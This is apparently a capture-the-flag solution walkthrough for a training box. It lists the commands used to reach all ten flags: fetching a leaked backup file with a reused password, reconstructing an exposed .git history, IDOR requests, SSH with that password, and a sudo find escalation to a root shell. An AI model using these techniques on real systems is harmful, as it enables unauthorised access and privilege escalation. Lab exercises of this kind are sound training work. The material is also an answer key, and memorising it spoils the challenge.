# Build One: The MVP — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation, and cross-checked all 10
flag values against `HMAC-SHA256(team_secret, f"palimpsest-noob-mvp:{n}")[:10]`
wrapped `HLC{...}` — the same formula `ctf-platform/app/flags.py`
uses to validate a submission. **No bugs found; nothing changed.**

## Full verified chain

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-noob-mvp:latest
```

**Flag 1** — homepage, plaintext recon flag:
```
curl http://<host>:5000/
```

**Flag 2** — the leftover backup script, reachable because the webroot
is served as a raw directory copy with nothing excluded:
```
curl http://<host>:5000/legacy-admin/backup.php.bak
# DB_PASS = 'Palimpsest2017!' -- also the 'deploy' Linux account's password
```

**Flag 3** — the exposed `.git` history. The dumb-HTTP protocol isn't
actually served (no `git-http-backend`), but every loose object under
`.git/objects/<xx>/<rest>` is served as a raw file by the same
catch-all route, which is enough to walk the graph manually:
```
curl http://<host>:5000/.git/HEAD            # -> ref: refs/heads/master
curl http://<host>:5000/.git/refs/heads/master   # -> HEAD commit sha
# fetch that commit object from .git/objects/<sha[:2]>/<sha[2:]>,
# `git cat-file -p` it inside a scratch `git init` repo, walk `parent`
# back one commit ("add internal deploy notes"), fetch its tree, find
# DEPLOY_NOTES.txt's blob sha, fetch + cat-file -p it.
# -> Flag 3 is inside that recovered DEPLOY_NOTES.txt
```

**Flags 4 & 5** — plain IDOR, no auth/ownership check at all:
```
curl http://<host>:5000/api/orders/1004   # Flag 4
curl http://<host>:5000/account/1         # Flag 5
```

**Flags 6 & 7** — SSH in with the password leaked via Flags 2/3 (same
password reused for the Linux account):
```
ssh deploy@<host>   # password: Palimpsest2017!
cat user.txt         # Flag 6
cat notes.txt         # Flag 7 + the sudo/find hint
```

**Flags 8, 9, 10** — GTFOBins `find`, passwordless sudo:
```
sudo -l   # (ALL) NOPASSWD: /usr/bin/find
sudo find /var/log/palimpsest_ops.log -exec cat {} \;      # Flag 8, read-only
sudo find . -maxdepth 0 -exec /bin/bash -p \;               # full root shell
cat /root/migration_notes.txt   # Flag 9
cat /root/root.txt               # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
